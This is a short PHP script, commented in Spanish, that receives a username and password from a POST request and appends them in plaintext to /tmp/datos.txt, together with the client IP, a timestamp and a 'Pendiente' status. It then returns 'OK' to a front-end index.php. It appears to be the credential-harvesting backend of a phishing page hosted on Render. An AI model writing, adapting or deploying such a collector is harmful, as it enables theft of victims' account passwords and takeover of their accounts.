<?php
session_start();

// IMPORTANTE: En producción, los errores NO deben mostrarse en pantalla.
// Descomenta las siguientes líneas solo si necesitas depurar.
// ini_set('display_errors', 1);
// error_reporting(E_ALL);

// Nos aseguramos de que solo se ejecute si es una petición POST
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    
    // 1. Capturamos y limpiamos los datos de entrada
    $usuario = isset($_POST['usr']) ? trim($_POST['usr']) : 'No capturado';
    $clave = isset($_POST['pwd']) ? trim($_POST['pwd']) : 'No capturado';

    // Sanitización básica para evitar inyección de código en los logs
    $usuario = htmlspecialchars($usuario, ENT_QUOTES, 'UTF-8');
    $clave = htmlspecialchars($clave, ENT_QUOTES, 'UTF-8');

    // 2. Capturamos la IP real (Esencial en Render porque usa balanceadores de carga)
    $ip_cliente = $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'] ?? 'IP Desconocida';
    
    // Si hay múltiples IPs en el header (X-Forwarded-For), tomamos la primera
    if (strpos($ip_cliente, ',') !== false) {
        $ip_parts = explode(',', $ip_cliente);
        $ip_cliente = trim($ip_parts[0]);
    }

    // 3. Creamos el registro con un formato más limpio
    $fecha = date("Y-m-d H:i:s");
    $registro = "Fecha: {$fecha} | IP: {$ip_cliente} | Usuario: {$usuario} | Clave: {$clave} | Estado: Pendiente\n";

    // 4. Definimos la ruta del archivo en /tmp
    $ruta = "/tmp/datos.txt";
    
    // Nos aseguramos de que el archivo exista (o lo creamos si no está)
    if (!file_exists($ruta)) {
        @file_put_contents($ruta, "");
    }
    
    // 5. Escribimos el registro de forma segura
    // Usamos LOCK_EX para evitar que múltiples peticiones simultáneas corrompan el archivo
    $resultado = @file_put_contents($ruta, $registro, FILE_APPEND | LOCK_EX);

    // 6. Enviamos la respuesta al JavaScript del index.php
    if ($resultado !== false) {
        // El index.php espera recibir "OK" para saber que todo salió bien
        echo "OK";
    } else {
        // Si falla la escritura, enviamos un error
        http_response_code(500);
        echo "ERROR_ESCRITURA";
    }
    
    exit();

} else {
    // Si alguien intenta acceder directamente a este archivo sin POST, lo bloqueamos
    http_response_code(405); // Método no permitido
    echo "Método no permitido";
    exit();
}
?>
